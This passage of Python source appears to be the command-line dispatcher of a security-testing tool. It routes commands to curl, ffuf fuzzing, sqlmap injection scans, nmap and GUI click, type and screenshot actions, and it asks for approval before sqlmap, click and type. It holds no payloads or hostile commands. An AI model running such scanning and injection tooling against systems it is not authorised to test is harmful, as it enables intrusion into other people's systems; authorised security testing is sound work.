        brain = Brain(store, approved=False)
        res = brain.curl_url(args.url)
        print_result(res)
        return 0 if res.status == "success" else 1

    if args.cmd == "ffuf":
        brain = Brain(store, approved=False)
        res = brain.ffuf(args.url, args.wordlist)
        print_result(res)
        return 0 if res.status == "success" else 1

    if args.cmd == "sqlmap":
        if not approved:
            approved = confirm_approval("sqlmap", args.url)
        brain = Brain(store, approved=approved)
        res = brain.sqlmap(args.url)
        print_result(res)
        if res.status == "needs_approval":
            return 2
        store.add_finding(f"SQLMap {args.url}", res.summary)
        return 0 if res.status == "success" else 1

    if args.cmd == "screenshot":
        res = gui.screenshot(args.label)
        print_result(res)
        return 0 if res.status == "success" else 1

    if args.cmd == "browser":
        res = gui.browser_screenshot(args.url, args.label or None)
        print_result(res)
        return 0 if res.status == "success" else 1

    if args.cmd == "ocr":
        res = gui.ocr(args.image)
        print_result(res)
        return 0 if res.status == "success" else 1

    if args.cmd == "click":
        ok = approved or confirm_approval("click", f"({args.x}, {args.y})")
        res = gui.click(args.x, args.y, approved=ok)
        print_result(res)
        if res.status == "needs_approval":
            return 2
        return 0 if res.status == "success" else 1

    if args.cmd == "type":
        ok = approved or confirm_approval("type", "focused window")
        res = gui.type_text(args.text, approved=ok)
        print_result(res)
        if res.status == "needs_approval":
            return 2
        return 0 if res.status == "success" else 1

    if args.cmd == "report":
        from skills.report_skill import run as run_report

        print(run_report(args.target)["summary"])
        return 0

    if args.cmd == "demo":
        brain = Brain(store, approved=False)
        print("[*] Demo: ping + nmap + screenshot")
        r1 = brain.ping(args.target)
        print_result(r1)
        r2 = brain.nmap(args.target)
        print_result(r2)
        r3 = gui.screenshot("demo")
        print_result(r3)
        store.add_finding("Demo run", f"Target: {args.target}\nPing: {r1.status}\nNmap: {r2.status}\nScreenshot: {r3.status}")
        print(f"[*] Findings saved to: {store.findings_path}")
        return 0

    return 0


if __name__ == "__main__":
    raise SystemExit(main())